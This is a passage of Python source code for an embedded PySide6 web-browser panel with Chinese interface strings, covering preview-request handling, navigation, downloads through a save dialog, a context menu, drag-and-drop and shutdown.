        self.set_location(target.toDisplayString())
        self.pages.setCurrentWidget(self.view)
        self._preview_timer.start(45000)
        self.view.load(target)

    def _cancel_preview(self, code, message):
        request, self._preview_request = self._preview_request, None
        self._preview_timer.stop()
        self._preview_started = False
        if request is not None:
            request.reject(code, message)

    def _preview_loading_changed(self, info):
        from PySide6.QtWebEngineCore import QWebEngineLoadingInfo
        request = self._preview_request
        if request is None:
            return
        if request.future.done():
            self._cancel_preview('preview_cancelled', '预览请求已取消。')
            return
        status = info.status()
        states = QWebEngineLoadingInfo.LoadStatus
        if status == states.LoadStartedStatus:
            if info.url() == QUrl(request.url):
                self._preview_started = True
            return
        if not self._preview_started:
            return
        # Ignore cancellation/completion of the page that preceded this request.
        if info.url() not in (QUrl(request.url), self.view.url()):
            return
        controller = getattr(self.owner.host, 'session_controller', None)
        if request.scope is not None and (controller is None or not request.scope.accepts(controller.identity)):
            self._cancel_preview('preview_scope_changed', '会话已切换，不能确认原会话的预览结果。')
            return
        if status != states.LoadSucceededStatus:
            self._cancel_preview('preview_load_failed', info.errorString() or '页面加载失败或已停止，请检查前端服务。')
            return
        if not self.isVisible():
            self._cancel_preview('preview_not_visible', '页面已加载，但右侧浏览器已被收起或切换，请回到浏览器标签查看。')
            return
        self._preview_request = None
        self._preview_timer.stop()
        self._preview_started = False
        request.respond({'status': 'loaded', 'target': 'panel', 'code': 'ok',
                         'requested_url': request.url, 'url': self.view.url().toString(),
                         'title': self.view.title(),
                         'message': '页面已在右侧面板加载；尚未验证交互功能。'})

    def _url_changed(self, url):
        if url.toString() != 'about:blank':
            self.url.setText(url.toDisplayString())
            # 页面加载完会再写一次地址（跳转后是最终地址）：同样把显示拨回开头，
            # 否则上面 `set_location` 做的那一下会被这一次 `setText` 抵掉。
            self._show_location_head()
        self._sync_navigation()

    def _title_changed(self, title):
        index = self.owner._find_tab(self.owner.TAB_BROWSER, self)
        if index >= 0:
            self.owner.tabs.setTabText(index, title if title and title != 'about:blank' else '新标签页')
            self.owner.tabs.setTabToolTip(index, self.url.text() or '浏览器')

    def _sync_navigation(self):
        if self.view is not None:
            self.back_button.setEnabled(self.view.history().canGoBack())
            self.forward_button.setEnabled(self.view.history().canGoForward())

    def _load_started(self):
        self._loading = True
        self.progress.setValue(0)
        self.progress.show()
        self.progress.raise_()

    def _load_finished(self, ok):
        self._loading = False
        self.progress.hide()
        self._sync_navigation()
        if self.view.url().toString() == 'about:blank':
            return
        if ok:
            self.pages.setCurrentWidget(self.view)
        else:
            self.hint.setText('无法打开此网页\n请检查地址或网络连接')
            self.retry.show()
            self.pages.setCurrentWidget(self.empty)

    def back(self):
        self._cancel_preview('preview_navigation_changed', '已手动后退，原预览请求已结束。')
        if self.view is not None:
            self.pages.setCurrentWidget(self.view)
            history = self.view.history()
            if history.canGoBack():
                history.goToItem(history.itemAt(history.currentItemIndex() - 1))

    def forward(self):
        self._cancel_preview('preview_navigation_changed', '已手动前进，原预览请求已结束。')
        if self.view is not None:
            self.pages.setCurrentWidget(self.view)
            history = self.view.history()
            if history.canGoForward():
                history.goToItem(history.itemAt(history.currentItemIndex() + 1))

    def reload(self):
        self._cancel_preview('preview_navigation_changed', '已手动刷新，原预览请求已结束。')
        if self.view is not None:
            self.pages.setCurrentWidget(self.view)
            self.view.reload()
        elif self.url.text():
            self.open_location()

    def _download(self, download):
        target, _ = QFileDialog.getSaveFileName(self, '保存下载文件', download.suggestedFileName())
        if target:
            download.setDownloadDirectory(str(Path(target).parent))
            download.setDownloadFileName(Path(target).name)
            download.accept()
        else:
            download.cancel()

    def show_menu(self):
        # 与项目菜单、终端菜单同一种圆角卡片（原生 QMenu 是直角方窗）。
        menu = rounded_menu(self)
        menu.addAction('在系统浏览器打开', lambda: QDesktopServices.openUrl(browser_url(self.url.text(), self.root)))
        menu.addAction('复制地址', lambda: QApplication.clipboard().setText(self.url.text()))
        menu.addSeparator()
        menu.addAction('打开本地文件…', self.choose_file)
        if self.view is not None:
            menu.addAction('放大', lambda: self.view.setZoomFactor(min(3, self.view.zoomFactor() + .1)))
            menu.addAction('缩小', lambda: self.view.setZoomFactor(max(.25, self.view.zoomFactor() - .1)))
            menu.addAction('重置缩放', lambda: self.view.setZoomFactor(1))
        menu.exec(self.menu_button.mapToGlobal(self.menu_button.rect().bottomLeft()))

    def choose_file(self):
        path, _ = QFileDialog.getOpenFileName(self, '打开网页', str(self.root), '网页 (*.html *.htm);;所有文件 (*)')
        if path:
            self.open_path(path)

    def dragEnterEvent(self, event):
        if event.mimeData().hasUrls() or event.mimeData().hasText():
            event.acceptProposedAction()

    def dropEvent(self, event):
        urls = event.mimeData().urls()
        self.set_location((urls[0].toLocalFile() or urls[0].toString()) if urls else event.mimeData().text())
        self.open_location()
        event.acceptProposedAction()

    def shutdown(self):
        self._cancel_preview('preview_closed', '应用已关闭，预览请求已结束。')
        if self.view is not None:
            self.view.stop()
        discard_prewarmed_view()
